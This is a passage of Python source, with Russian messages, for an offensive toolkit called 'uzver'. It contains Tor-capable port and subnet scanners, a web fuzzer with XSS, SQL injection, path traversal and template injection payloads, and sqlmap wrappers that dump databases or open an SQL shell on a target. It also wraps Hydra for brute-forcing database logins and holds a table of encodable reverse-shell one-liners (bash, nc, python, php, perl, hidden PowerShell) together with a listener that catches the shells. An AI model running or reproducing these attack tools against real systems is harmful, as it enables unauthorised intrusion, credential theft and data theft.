             1433, 1521, 1723, 2049, 2181, 2222, 2375, 3000, 3128, 3306, 3389, 4443,
             5000, 5060, 5432, 5601, 5672, 5900, 5985, 6379, 6443, 7001, 8000, 8080,
             8081, 8086, 8443, 8888, 9000, 9090, 9092, 9200, 10000, 11211, 15672, 27017]

SERVICES = {21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns", 80: "http",
            110: "pop3", 111: "rpcbind", 135: "msrpc", 139: "netbios", 143: "imap",
            161: "snmp", 389: "ldap", 443: "https", 445: "smb", 465: "smtps",
            514: "syslog", 587: "submission", 636: "ldaps", 993: "imaps",
            995: "pop3s", 1433: "mssql", 1521: "oracle", 2049: "nfs", 2375: "docker",
            3000: "grafana", 3306: "mysql", 3389: "rdp", 5432: "postgres",
            5601: "kibana", 5900: "vnc", 5985: "winrm", 6379: "redis",
            8080: "http-alt", 8443: "https-alt", 9200: "elastic", 11211: "memcached",
            27017: "mongodb"}

NET_PROBE_PORTS = (80, 443, 22, 445, 3389, 8080)

def parse_ports(spec):
    ports = set()
    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        if "-" in part:
            lo_s, hi_s = part.split("-", 1)
            lo, hi = int(lo_s), int(hi_s)
            if lo < 1 or hi < lo:
                continue
            ports.update(range(lo, min(hi, 65535) + 1))
        else:
            p = int(part)
            if 0 < p < 65536:
                ports.add(p)
    return sorted(ports)

async def _tcp_probe(host, port, timeout=1.5):
    try:
        r, w = await asyncio.wait_for(asyncio.open_connection(host, port), timeout)
    except (OSError, asyncio.TimeoutError):
        return None
    banner = b""
    try:
        banner = await asyncio.wait_for(r.read(512), 0.7)
    except Exception:
        pass
    w.close()
    try:
        await w.wait_closed()
    except Exception:
        pass
    return banner

async def scan_ports(host, ports, timeout, conns):
    sem = asyncio.Semaphore(conns)

    async def one(p):
        async with sem:
            b = await _tcp_probe(host, p, timeout)
            return (p, b) if b is not None else None

    res = await asyncio.gather(*(one(p) for p in ports))
    return sorted((r for r in res if r), key=lambda x: x[0])

def _onion_probe(host, port, timeout):
    try:
        s = _socks5_connect(host, port, timeout)
    except OSError:
        return None
    banner = b""
    try:
        s.settimeout(0.7)
        banner = s.recv(512)
    except OSError:
        pass
    s.close()
    return banner

def scan_ports_onion(host, ports, timeout, workers=32):
    res = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        for p, b in zip(ports, ex.map(lambda port: _onion_probe(host, port, timeout),
                                      ports)):
            if b is not None:
                res.append((p, b))
    return res

def _banner_text(b):
    txt = b.decode("utf-8", "replace")
    txt = re.sub(r"[^\x20-\x7e]+", " ", txt).strip()
    return txt[:70]

def _scan_path(host):
    return SCANS / (re.sub(r"[^A-Za-z0-9._-]", "_", host) + ".json")

def _save_scan(host, res):
    SCANS.mkdir(parents=True, exist_ok=True)
    _scan_path(host).write_text(json.dumps({
        "host": host, "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
        "open": [{"port": p, "banner": _banner_text(b)} for p, b in res]},
        ensure_ascii=False, indent=2), encoding="utf-8")

def cmd_scan_ports(a):
    ports = parse_ports(a.ports) if a.ports else TOP_PORTS
    t0 = time.perf_counter()
    if _is_onion(a.host):
        res = scan_ports_onion(a.host, ports, a.timeout)
    else:
        if not _ensure_direct("scan ports"):
            return 69
        res = asyncio.run(scan_ports(a.host, ports, a.timeout, a.conns))
    dt = time.perf_counter() - t0
    if a.diff:
        base_f = _scan_path(a.host)
        if not base_f.exists():
            err(f"нет базового снимка — сначала: scan ports {a.host} ... --save")
            return
        try:
            base = json.loads(base_f.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError) as e:
            err(f"снимок битый: {e}")
            return
        old = {r["port"] for r in base.get("open", [])}
        new = {p for p, _ in res}
        added, removed = sorted(new - old), sorted(old - new)
        head(f"diff {a.host} против снимка {base.get('ts', '?')}")
        if not (added or removed):
            ok("поверхность не изменилась")
        if added:
            warn("НОВЫЕ порты: " + ", ".join(
                f"{p} ({SERVICES.get(p, '?')})" for p in added))
        if removed:
            ok("закрылись: " + ", ".join(
                f"{p} ({SERVICES.get(p, '?')})" for p in removed))
        if a.save:
            _save_scan(a.host, res)
            ok(f"базовый снимок обновлён: {_scan_path(a.host)}")
        return
    if a.save:
        _save_scan(a.host, res)
        ok(f"базовый снимок: {_scan_path(a.host)}")
    rows = [[p, SERVICES.get(p, "?"), _banner_text(b) or "-"] for p, b in res]
    if a.json:
        print(json.dumps({"host": a.host,
                          "open": [{"port": p, "service": SERVICES.get(p),
                                    "banner": _banner_text(b)} for p, b in res],
                          "scanned": len(ports), "seconds": round(dt, 2)},
                         ensure_ascii=False, indent=2))
        return
    head(f"скан {a.host}: {len(ports)} портов за {dt:.1f} с")
    if rows:
        table(rows, ["порт", "сервис", "баннер"])
    else:
        warn("открытых портов нет")
    ok(f"открыто: {len(res)}")

def cmd_scan_host(a):
    if _is_onion(a.host):
        head(f"обзор {a.host} (onion-сервис Tor)")
        res = scan_ports_onion(a.host, TOP_PORTS, a.timeout)
    else:
        if not _ensure_direct("scan host"):
            return 69
        ips = resolve(a.host)
        head(f"обзор {a.host} → {', '.join(ips) or 'нет A-записи'}")
        res = asyncio.run(scan_ports(a.host, TOP_PORTS, a.timeout, a.conns))
    table([[p, SERVICES.get(p, "?"), _banner_text(b) or "-"] for p, b in res],
          ["порт", "сервис", "баннер"])
    for scheme, port in (("http", 80), ("https", 443), ("http", 8080), ("https", 8443)):
        if any(p == port for p, _ in res):
            r = http_fetch(f"{scheme}://{a.host}:{port}/", a.timeout)
            if "error" in r:
                warn(f"{scheme}:{port} — {r['error']}")
                continue
            title = re.search(r"<title[^>]*>(.*?)</title>",
                              r["body"].decode("utf-8", "replace"), re.S | re.I)
            ok(f"{scheme}:{port} → {r['status']} "
               f"{title.group(1).strip()[:60] if title else ''}")

def cmd_scan_arp(a):
    """Соседи в локальной сети по ARP-таблице — без root."""
    try:
        out = subprocess.run(["arp", "-a"], capture_output=True, text=True,
                             timeout=10).stdout
    except (OSError, subprocess.SubprocessError) as e:
        err(f"arp: {e}")
        return
    rows = []
    for m in re.finditer(r"\(?(\d+\.\d+\.\d+\.\d+)\)?\s+at\s+([0-9a-fA-F:.-]+)"
                         r"(?:\s+on\s+(\S+))?", out):
        rows.append([m.group(1), m.group(2).lower(), m.group(3) or "-"])
    if not rows:
        for m in re.finditer(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{17})\s+(\S+)", out):
            rows.append([m.group(1), m.group(2).replace("-", ":").lower(), m.group(3)])
    seen, uniq = set(), []
    for r in rows:
        if r[0] not in seen:
            seen.add(r[0])
            uniq.append(r)
    if a.json:
        print(json.dumps([{"ip": r[0], "mac": r[1], "iface": r[2]} for r in uniq],
                         ensure_ascii=False, indent=2))
        return
    head("ARP-таблица (кто замечен рядом)")
    table(uniq, ["ip", "mac", "интерфейс"]) if uniq else warn("таблица пуста")
    ok(f"соседей: {len(uniq)}")

async def _net_one(host, ports, sem, timeout):
    async with sem:
        for p in ports:
            try:
                r, w = await asyncio.wait_for(
                    asyncio.open_connection(host, p), timeout)
                w.close()
                try:
                    await w.wait_closed()
                except Exception:
                    pass
                return host, p
            except Exception:
                continue
    return None

def cmd_scan_net(a):
    """TCP-пинг подсети: кто живой и на каком порту ответил."""
    if not _ensure_direct("scan net"):
        return 69
    try:
        net = ipaddress.ip_network(a.net, strict=False)
    except ValueError as e:
        err(f"подсеть: {e}")
        return
    hosts = [str(h) for h in net.hosts()]
    if len(hosts) > 4096:
        err(f"{net} — {len(hosts)} хостов, сузь до /20")
        return
    ports = parse_ports(a.ports) if a.ports else list(NET_PROBE_PORTS)
    head(f"подсеть {net}: {len(hosts)} хостов, проба {ports}")
    sem = asyncio.Semaphore(a.conns)

    async def run():
        res = await asyncio.gather(*(_net_one(h, ports, sem, a.timeout)
                                     for h in hosts))
        return [r for r in res if r]

    found = asyncio.run(run())
    found.sort(key=lambda x: ipaddress.ip_address(x[0]))
    if a.json:
        print(json.dumps([{"host": h, "port": p} for h, p in found],
                         ensure_ascii=False, indent=2))
        return
    table([[h, p, SERVICES.get(p, "?")] for h, p in found],
          ["ip", "порт", "сервис"])
    ok(f"живых: {len(found)}/{len(hosts)}")

def cmd_scan_fast(a):
    """Скоростной обзор подсети masscan'ом (обычно нужен root)."""
    if not _which("masscan"):
        err("masscan не найден — сборка из исходников или brew install masscan")
        return
    if getattr(a, "tor", False) or USE_TOR:
        warn("Masscan отправляет raw-пакеты напрямую и обходит Tor")
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        warn("masscan требует root — если ругнётся, запусти uzver через sudo")
    head(f"masscan {a.net} порты {a.ports} rate {a.rate}")
    return _run(["masscan", a.net, "-p", a.ports, "--rate", str(a.rate)])

def cmd_scan_nmap(a):
    """nmap: детальный скан с определением сервисов и скриптами NSE."""
    if not _which("nmap"):
        err("nmap не найден — .dmg с nmap.org")
        return
    through_tor = getattr(a, "tor", False) or USE_TOR
    args = ["nmap", "-sT" if through_tor else "-sV", "-T4"]
    if not through_tor:
        args.append("-sC")
    if a.ports:
        args += ["-p", a.ports]
    if a.udp:
        args.append("-sU")
    if a.os:
        if through_tor:
            err("определение ОС (-O) не поддерживается через Tor")
            return 2
        args.append("-O")
    args.append(a.host)
    head("nmap → " + a.host)
    return _run(args)

# ─────────────────────────── web ────────────────────────────
DIR_WORDS = ("admin login api .git .env backup config.php index.php robots.txt sitemap.xml "
             "uploads static assets js css images phpinfo.php server-status .htaccess "
             "wp-admin wp-login.php dashboard panel console debug test dev old tmp logs "
             "db.sql dump.sql .DS_Store crossdomain.xml actuator swagger-ui health").split()

FUZZ = {
    "xss": ["<script>alert(1)</script>", '"><svg/onload=alert(1)>', "'-alert(1)-'"],
    "sqli": ["'", '"', "' OR '1'='1", "1)) OR 1=1--", "1' AND 1=1--"],
    "lfi": ["../../../../etc/passwd", "....//....//etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"],
    "redirect": ["//example.org", "https://example.org"],
    "ssti": ["{{7*7}}", "${7*7}"],
}

def _fuzz_hit(kind, payload, text):
    hits = []
    if payload and payload in text:
        hits.append("отражение")
    if kind == "sqli" and re.search(
            r"SQL syntax|mysql_fetch|ORA-\d{5}|PostgreSQL.{0,20}ERROR|"
            r"SQLite/JDBCDriver|Unclosed quotation", text, re.I):
        hits.append("SQL-ошибка")
    if kind == "lfi" and "root:x:0:0:" in text:
        hits.append("/etc/passwd")
    if kind == "ssti" and payload == "{{7*7}}" and "49" in text and "{{7*7}}" not in text:
        hits.append("SSTI 7*7=49")
    return hits

async def _dir_one(base, path, sem, timeout):
    async with sem:
        url = base.rstrip("/") + "/" + path.lstrip("/")
        r = await asyncio.to_thread(http_fetch, url, timeout, "GET")
        if "error" in r:
            return None
        return [r["status"], len(r["body"]), url]

async def _dir_all(base, paths, conns, timeout):
    sem = asyncio.Semaphore(conns)
    res = await asyncio.gather(*(_dir_one(base, p, sem, timeout) for p in paths))
    return [r for r in res if r]

def cmd_web_dir(a):
    paths = DIR_WORDS
    if a.wordlist:
        paths = [w.strip() for w in Path(a.wordlist).read_text().splitlines()
                 if w.strip() and not w.startswith("#")]
    exts = [e.strip() for e in (a.ext or "").split(",") if e.strip()]
    full = list(paths)
    for p in paths:
        for e in exts:
            full.append(f"{p}.{e}")
    res = asyncio.run(_dir_all(a.url, full, a.threads, a.timeout))
    codes = {int(c) for c in a.codes.split(",")} if a.codes else None
    if codes:
        res = [r for r in res if r[0] in codes]
    res.sort(key=lambda r: (r[0], r[2]))
    if a.json:
        print(json.dumps([{"status": c, "len": n, "url": u} for c, n, u in res],
                         ensure_ascii=False, indent=2))
        return
    head(f"перебор путей {a.url} ({len(full)} запросов)")
    table([[c, n, u] for c, n, u in res], ["код", "байт", "url"])
    ok(f"найдено {len(res)}")

def _temp_wordlist(words):
    """ffuf хочет файл — кладём в ~/.uzver и возвращаем путь."""
    ROOT.mkdir(parents=True, exist_ok=True)
    p = ROOT / "wordlist.txt"
    p.write_text("\n".join(words), encoding="utf-8")
    return p

def cmd_web_ffuf(a):
    """ffuf: быстрый фаззинг директорий и параметров."""
    executable = _which("ffuf")
    if not executable:
        err("ffuf не найден — бинарник с github.com/ffuf/ffuf")
        return
    wl = a.wordlist
    if not wl:
        words = DIR_WORDS
        if a.ext:
            words = [f"{w}.{e}" for w in words
                     for e in a.ext.split(",") if e.strip()]
        wl = str(_temp_wordlist(words))
    url = a.url if "FUZZ" in a.url else a.url.rstrip("/") + "/FUZZ"
    args = [executable, "-u", url, "-w", wl, "-t", str(a.threads),
            "-mc", a.codes or "200,204,301,302,307,401,403", "-s"]
    if a.ext and "FUZZ" in url:
        args += ["-e", ",".join("." + e.strip() for e in a.ext.split(","))]
    head(f"ffuf → {url}")
    return _run(args)

def cmd_web_nuclei(a):
    """nuclei: уязвимости по шаблонам (CVE, мисконфиги, панели)."""
    executable = _which("nuclei")
    if not executable:
        err("nuclei не найден — бинарник с github.com/projectdiscovery/nuclei")
        return
    args = [executable, "-u", a.url, "-silent", "-severity", a.severity]
    if a.tags:
        args += ["-tags", a.tags]
    head(f"nuclei → {a.url} (severity {a.severity})")
    return _run(args)

def cmd_web_fuzz(a):
    parsed = urllib.parse.urlsplit(a.url)
    q = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    if not q and not a.param:
        err("в URL нет параметров — укажи --param name")
        return
    params = [a.param] if a.param else list(q)
    kinds = list(FUZZ) if a.kind == "all" else a.kind.split(",")
    rows = []
    for pname in params:
        for kind in kinds:
            for payload in FUZZ.get(kind, []):
                nq = {k: list(v) for k, v in q.items()}
                nq[pname] = [payload]
                url = urllib.parse.urlunsplit((
                    parsed.scheme, parsed.netloc, parsed.path,
                    urllib.parse.urlencode(nq, doseq=True), ""))
                r = http_fetch(url, a.timeout)
                if "error" in r:
                    continue
                hits = _fuzz_hit(kind, payload, r["body"].decode("utf-8", "replace"))
                if hits:
                    rows.append([pname, kind, payload[:26], r["status"], ", ".join(hits)])
    if a.json:
        print(json.dumps(rows, ensure_ascii=False, indent=2))
        return
    head(f"фаззинг {a.url}")
    table(rows, ["параметр", "тип", "payload", "код", "признак"]) if rows else warn("чисто")
    ok(f"срабатываний: {len(rows)}")

def cmd_web_crawl(a):
    host = urllib.parse.urlsplit(a.url).netloc
    seen, queue, out = set(), [(a.url, 0)], []
    while queue and len(seen) < a.max:
        url, depth = queue.pop(0)
        if url in seen or depth > a.depth:
            continue
        seen.add(url)
        r = http_fetch(url, a.timeout)
        if "error" in r:
            continue
        text = r["body"].decode("utf-8", "replace")
        links = re.findall(r'href=["\']([^"\'#]+)', text, re.I)
        forms = re.findall(r"<form[^>]*>", text, re.I)
        params = sorted(set(re.findall(r'name=["\']([^"\']+)["\']', text, re.I)))[:8]
        out.append([url, r["status"], len(links), len(forms), ",".join(params) or "-"])
        for ln in links:
            u = urllib.parse.urljoin(url, ln)
            if urllib.parse.urlsplit(u).netloc == host and u not in seen:
                queue.append((u, depth + 1))
    if a.json:
        print(json.dumps(out, ensure_ascii=False, indent=2))
        return
    head(f"обход {a.url} (глубина {a.depth})")
    table(out, ["url", "код", "ссылок", "форм", "поля"])

def cmd_web_katana(a):
    exe = _which("katana")
    if not exe:
        err("katana не найден в PATH или ~/go/bin")
        return 127
    args = [exe, "-u", a.url, "-d", str(a.depth), "-silent"]
    if a.jsonl:
        args += ["-jsonl"]
    return _run(args)

def cmd_bench_http(a):
    exe = _which("hey")
    if not exe:
        err("hey не найден в PATH или ~/go/bin")
        return 127
    return _run([exe, "-n", str(a.requests), "-c", str(a.concurrency), a.url])

# ─────────────────────────── db ────────────────────────────
def _sqlmap(url, extra):
    """Общий вызов sqlmap: живой вывод в терминал."""
    executable = _find_sqlmap()
    if not executable:
        err("sqlmap не найден в PATH. Установите его менеджером пакетов или добавьте каталог с sqlmap в PATH.")
        return 127
    return _run([executable, "-u", url, "--batch", "--random-agent"] + list(extra))

def cmd_db_sqli(a):
    """Проверка цели на SQL-инъекцию и список баз данных."""
    head(f"sqlmap → {a.url}")
    _sqlmap(a.url, ["--dbs"])

def cmd_db_tables(a):
    head(f"таблицы {a.db} на {a.url}")
    _sqlmap(a.url, ["-D", a.db, "--tables"])

def cmd_db_dump(a):
    what = f"{a.db}.{a.table}" if a.table else a.db
    head(f"дамп {what} с {a.url}")
    extra = ["-D", a.db, "--dump"]
    if a.table:
        extra = ["-D", a.db, "-T", a.table, "--dump"]
    _sqlmap(a.url, extra)

def cmd_db_shell(a):
    """Интерактивный SQL-шелл в чужой базе: SELECT/UPDATE/DELETE руками."""
    head(f"SQL-шелл → {a.url} (выход: x или q)")
    _sqlmap(a.url, ["--sql-shell"])

def cmd_db_brute(a):
    """Проверка доступности аутентификации БД через Hydra для поддерживаемых СУБД."""
    hydra = _which("hydra")
    hydra_modules = {"mysql": "mysql", "postgres": "postgres", "mssql": "mssql"}
    if not hydra:
        err("hydra не найдена в PATH; установите: sudo port install hydra")
        return
    if USE_TOR and not _require_tor_proxy():
        return 69
    if a.proto not in hydra_modules:
        err(f"Hydra не поддерживает {a.proto} в этой команде; доступны: mysql, postgres, mssql")
        return
    users = _wordlist(a.users, BRUTE_USERS)
    pws = _wordlist(a.passwords, BRUTE_PASS)
    if not users or not pws:
        err("пустые словари")
        return
    port = a.port or {"mysql": 3306, "mssql": 1433,
                     "postgres": 5432}[a.proto]
    head(f"hydra {a.proto} → {a.host}:{port}: "
         f"{len(users)} логинов × {len(pws)} паролей")
    user_file = a.users[1:] if a.users and a.users.startswith("@") else _write_temp_words(users)
    pass_file = a.passwords[1:] if a.passwords and a.passwords.startswith("@") else _write_temp_words(pws)
    args = [hydra, "-I", "-L", user_file,
            "-P", pass_file,
            "-s", str(port), "-t", "4", "-f", "-I", "-o", os.devnull,
            f"{hydra_modules[a.proto]}://{a.host}"]
    if a.stop:
        args.remove("-f")
    return _run(args)

def _write_temp_words(words):
    """Записывает встроенный список в временный файл для Hydra."""
    import tempfile
    f = tempfile.NamedTemporaryFile(mode="w", encoding="utf-8", prefix="uzver-words-", delete=False)
    with f:
        f.write("\n".join(words) + "\n")
    return f.name

def cmd_hydra_info(a):
    """Проверяет установленную Hydra, вызывая только её справку."""
    executable = shutil.which("hydra")
    if not executable:
        err("hydra не найдена в PATH; установите: sudo port install hydra")
        return 127
    return _run([executable, "-h"])

def cmd_tool_help(a):
    """Показывает справку или версию внешней утилиты без сетевого запуска."""
    executable = _which(a.tool)
    if not executable:
        err(f"{a.tool} не найдена в PATH")
        return 127
    args = ["--help"] if a.tool in ("hping3", "hydra", "john", "proxychains4", "hey", "patator") else ["--version"]
    return _run([executable, *args])

def cmd_hping_echo(a):
    """Ограниченная ICMP echo диагностика (без raw flood режимов)."""
    exe = _which("hping3") or _which("hping")
    if not exe:
        err("hping3 не найден в PATH")
        return 127
    if not 1 <= a.count <= 10:
        err("count должен быть в диапазоне 1..10")
        return 2
    return _run([exe, "--icmp", "--count", str(a.count), a.host])

def cmd_john_show(a):
    """Показывает уже найденные John результаты из локального hash-файла."""
    exe = _which("john")
    if not exe:
        err("john не найден в PATH")
        return 127
    args = [exe, "--show"]
    if a.format:
        args.append(f"--format={a.format}")
    args.append(a.hashfile)
    return _run(args)

def cmd_chisel_info(a):
    """Показывает версию Chisel; произвольные туннели не запускаются."""
    exe = _which("chisel")
    if not exe:
        err("chisel не найден в PATH или ~/go/bin")
        return 127
    return _run([exe, "--version"])

# ───────────────────────── payloads ─────────────────────────
SHELLS = {
    "bash": "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
    "bash196": "0<&196;exec 196<>/dev/tcp/{lhost}/{lport}; sh <&196 >&196 2>&196",
    "nc": "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {lhost} {lport} >/tmp/f",
    "python": 'python3 -c \'import socket,subprocess,os;s=socket.socket();'
              's.connect(("{lhost}",{lport}));[os.dup2(s.fileno(),f) for f in (0,1,2)];'
              'subprocess.call(["/bin/sh","-i"])\'',
    "php": "php -r '$s=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "perl": "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};"
            "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            "if(connect(S,sockaddr_in($p,inet_aton($i))))"
            "{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");"
            "exec(\"/bin/sh -i\");};'",
    "powershell": "powershell -nop -w hidden -c \"$c=New-Object Net.Sockets.TCPClient"
                 "('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
                 "while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object "
                 "Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);"
                 "$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);"
                 "$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\"",
}

def _encode(s, kind):
    b = s.encode()
    if kind == "b64":
        return base64.b64encode(b).decode()
    if kind == "url":
        return urllib.parse.quote(s, safe="")
    if kind == "hex":
        return b.hex()
    return s

def cmd_payload(a):
    if a.action == "list":
        table([[k, v.format(lhost="LHOST", lport="LPORT")[:60]] for k, v in SHELLS.items()],
              ["тип", "шаблон"])
        return
    tpl = SHELLS.get(a.kind)
    if not tpl:
        err(f"нет такого типа: {a.kind}. Доступно: {', '.join(SHELLS)}")
        return
    out = _encode(tpl.format(lhost=a.lhost, lport=a.lport), a.encode)
    if a.json:
        print(json.dumps({"kind": a.kind, "encode": a.encode, "payload": out},
                         ensure_ascii=False, indent=2))
        return
    print(out)

# ─────────────────────────── listen ─────────────────────────
def _listen_posix(conn):
    import select
    import termios
    import tty
    old = termios.tcgetattr(sys.stdin)
    try:
        tty.setraw(sys.stdin.fileno())
        while True:
            r, _, _ = select.select([sys.stdin, conn], [], [])
            if sys.stdin in r:
                ch = sys.stdin.read(1)
                if ch == "\x1d":          # Ctrl-] — выход из сессии
                    break
                if ch == "\r":
                    ch = "\n"
                conn.sendall(ch.encode())
            if conn in r:
                data = conn.recv(4096)
                if not data:
                    break
                sys.stdout.buffer.write(data)
                sys.stdout.buffer.flush()
    except OSError:
        pass
    finally:
        termios.tcsetattr(sys.stdin, termios.TCSADRAIN, old)

def _listen_win(conn):
    import msvcrt
    import threading
    stop = threading.Event()

    def pump():
        try:
            while True:
                data = conn.recv(4096)
                if not data:
                    break
                sys.stdout.buffer.write(data)
                sys.stdout.buffer.flush()
        except OSError:
            pass
        stop.set()

    threading.Thread(target=pump, daemon=True).start()
    while not stop.is_set():
        if msvcrt.kbhit():
            ch = msvcrt.getwch()
            if ch == "\x1d":
                break
            if ch == "\r":
                ch = "\n"
            try:
                conn.sendall(ch.encode())
            except OSError:
                break

def cmd_listen(a):
    """Ловец реверс-шеллов: слушает порт и отдаёт интерактивную сессию."""
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind((a.host, a.port))
    except OSError as e:
        err(f"listen: {e}")
        return
    srv.listen(1)
    srv.settimeout(a.timeout or None)
    head(f"ловец на {a.host}:{a.port}"
         + (f", жду {a.timeout:.0f} с" if a.timeout else ", жду бесконечно")
         + ". выход Ctrl-], Ctrl-C уходит в шелл")
    try:
        conn, addr = srv.accept()
    except socket.timeout:
        warn("никто не подключился")
        srv.close()
        return
    except OSError:
        srv.close()
        return
    ok(f"шелл от {addr[0]}:{addr[1]}")
    conn.settimeout(None)
    if os.name == "nt":
        _listen_win(conn)
    else:
        _listen_posix(conn)
    conn.close()
    srv.close()
    print()
    warn("сессия закрыта")

# ─────────────────────────── crypto ──────────────────────────
# Формат UZ1: MAGIC(3) | salt(16) | nonce(16) | tag(32) | ciphertext.
MAGIC = b"UZ1"

def _keystream(key, nonce, n):
    buf, ctr = bytearray(), 0
    while len(buf) < n:
        buf += hmac.new(key, nonce + ctr.to_bytes(8, "big"), hashlib.sha256).digest()
        ctr += 1
    return bytes(buf[:n])

def _xor(data, ks):
    """Побайтовый XOR через operator.xor — быстрее int.from_bytes."""
    if not data:
        return b""
    return bytes(map(operator.xor, data, ks))

def encrypt_blob(data, password):
    salt, nonce = os.urandom(16), os.urandom(16)
    key = hashlib.scrypt(password.encode(), salt=salt, n=2 ** 14, r=8, p=1, dklen=32)
    ct = _xor(data, _keystream(key, nonce, len(data)))
    tag = hmac.new(key, MAGIC + salt + nonce + ct, hashlib.sha256).digest()
    return MAGIC + salt + nonce + tag + ct

def decrypt_blob(blob, password):
    if not blob.startswith(MAGIC) or len(blob) < 67:
        raise ValueError("не формат UZ1")
    salt, nonce, tag, ct = blob[3:19], blob[19:35], blob[35:67], blob[67:]
    key = hashlib.scrypt(password.encode(), salt=salt, n=2 ** 14, r=8, p=1, dklen=32)
    exp = hmac.new(key, MAGIC + salt + nonce + ct, hashlib.sha256).digest()
    if not hmac.compare_digest(tag, exp):
        raise ValueError("неверный пароль или файл повреждён")
    return _xor(ct, _keystream(key, nonce, len(ct)))

def cmd_crypto_enc(a):
    data = Path(a.file).read_bytes()
    pw = a.password or getpass.getpass("пароль: ")
    blob = encrypt_blob(data, pw)
    out = Path(a.out or (a.file + ".uz1"))
    out.write_bytes(blob)
    ok(f"{out}: {len(data)} → {len(blob)} байт")

def cmd_crypto_dec(a):
    blob = Path(a.file).read_bytes()
    pw = a.password or getpass.getpass("пароль: ")
    try:
        data = decrypt_blob(blob, pw)
    except ValueError as e:
        err(str(e))
        return
    out = Path(a.out or a.file.removesuffix(".uz1") + ".dec")
    out.write_bytes(data)
    ok(f"{out}: {len(data)} байт")

def cmd_crypto_hash(a):
    data = sys.stdin.buffer.read() if a.file == "-" else Path(a.file).read_bytes()
    algo = a.algo.lower().replace("-", "")
    try:
        h = hashlib.new(algo)
    except ValueError:
        err(f"нет алгоритма {algo}")
        return
    h.update(data)
    print(f"{h.hexdigest()}  {a.file}  ({len(data)} байт, {algo})")

def cmd_crypto_sign(a):
    data = Path(a.file).read_bytes()
    pw = a.password or getpass.getpass("пароль: ")
    key = hashlib.scrypt(pw.encode(), salt=b"uzver-sign", n=2 ** 14, r=8, p=1, dklen=32)
    print(hmac.new(key, data, hashlib.sha256).hexdigest())

STEGO_MARK = b"UZVER\x00"

def cmd_crypto_stego(a):
    if a.action == "hide":
        carrier = Path(a.carrier).read_bytes()
        payload = Path(a.payload).read_bytes()
        Path(a.out).write_bytes(carrier + STEGO_MARK + struct.pack("!I", len(payload)) + payload)
        ok(f"{a.out}: {len(payload)} байт внутри {len(carrier)} байт носителя")
        return
    data = Path(a.carrier).read_bytes()
    i = data.rfind(STEGO_MARK)
    if i < 0:
        err("маркер не найден")
        return
    ln = struct.unpack("!I", data[i + 6:i + 10])[0]
    Path(a.out).write_bytes(data[i + 10:i + 10 + ln])
    ok(f"{a.out}: {ln} байт")

# ─────────────────────────── chat ───────────────────────────
CHAT_HELLO = b"UZVER-CHAT-1"

def _send_frame(s, blob):
    s.sendall(struct.pack("!I", len(blob)) + blob)

def _recv_exact(s, n):
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            raise OSError("соединение закрыто")
        buf += chunk
    return buf

def _recv_frame(s):
    ln = struct.unpack("!I", _recv_exact(s, 4))[0]
    if not 0 < ln <= 1_000_000:
        raise OSError("кривой кадр чата")
    return _recv_exact(s, ln)

def _chat_loop(sock, password):
    """Шифрованный чат: UZ1-блоб на каждое сообщение, счётчик против replay.
    История нигде не хранится: только оперативка и экран, на диск не пишется."""
    import threading

    _send_frame(sock, encrypt_blob(CHAT_HELLO + os.urandom(8), password))
    try:
        hello = decrypt_blob(_recv_frame(sock), password)
    except (OSError, ValueError):
        err("пароль не совпал или это не uzver chat — связь закрыта")
        sock.close()
        return
    if not hello.startswith(CHAT_HELLO):
        err("протокол не совпал — это не uzver chat")
        sock.close()
        return
    ok("связь установлена, пароль подтверждён. Пиши; /exit — выход")

    state = {"run": True, "sent": 0, "got": 0}

    def receiver():
        while state["run"]:
            try:
                data = decrypt_blob(_recv_frame(sock), password)
            except (OSError, ValueError):
                if state["run"]:
                    warn("собеседник отключился")
                break
            if len(data) < 4:
                continue
            n = struct.unpack("!I", data[:4])[0]
            if n <= state["got"]:
                warn(f"кадр #{n} ≤ последнего #{state['got']} — похоже на replay, пропущен")
                continue
            state["got"] = n
            print(_c("36", f"  peer> {data[4:].decode('utf-8', 'replace')}"))
        state["run"] = False

    def sender():
        while state["run"]:
            try:
                line = input()
            except EOFError:
                break
            line = line.strip()
            if not line:
                continue
            if line in ("/exit", "/quit"):
                break
            if len(line) > 4096:
                line = line[:4096]
            state["sent"] += 1
            try:
                _send_frame(sock, encrypt_blob(
                    struct.pack("!I", state["sent"]) + line.encode(), password))
                print(_c("2", f"  я> {line}"))
            except OSError:
                break
        state["run"] = False
        try:
            sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass

    th = threading.Thread(target=receiver, daemon=True)
    th.start()
    try:
        sender()
    except KeyboardInterrupt:
        pass
    state["run"] = False
    try:
        sock.shutdown(socket.SHUT_RDWR)
    except OSError:
        pass
    th.join(timeout=2)
    sock.close()
    warn("чат закрыт; история не сохранена")

def cmd_chat(a):
    """Чат без истории: одна сторона ждёт, вторая подключается (--peer)."""
    if not a.port:
        err("укажи порт: uzver chat 4444 (ждать) или uzver chat --peer хост 4444")
        return
    password = a.password or getpass.getpass("пароль: ")
    if a.peer:
        if _is_onion(a.peer):
            head(f"чат → {a.peer}:{a.port} (через Tor)")
            try:
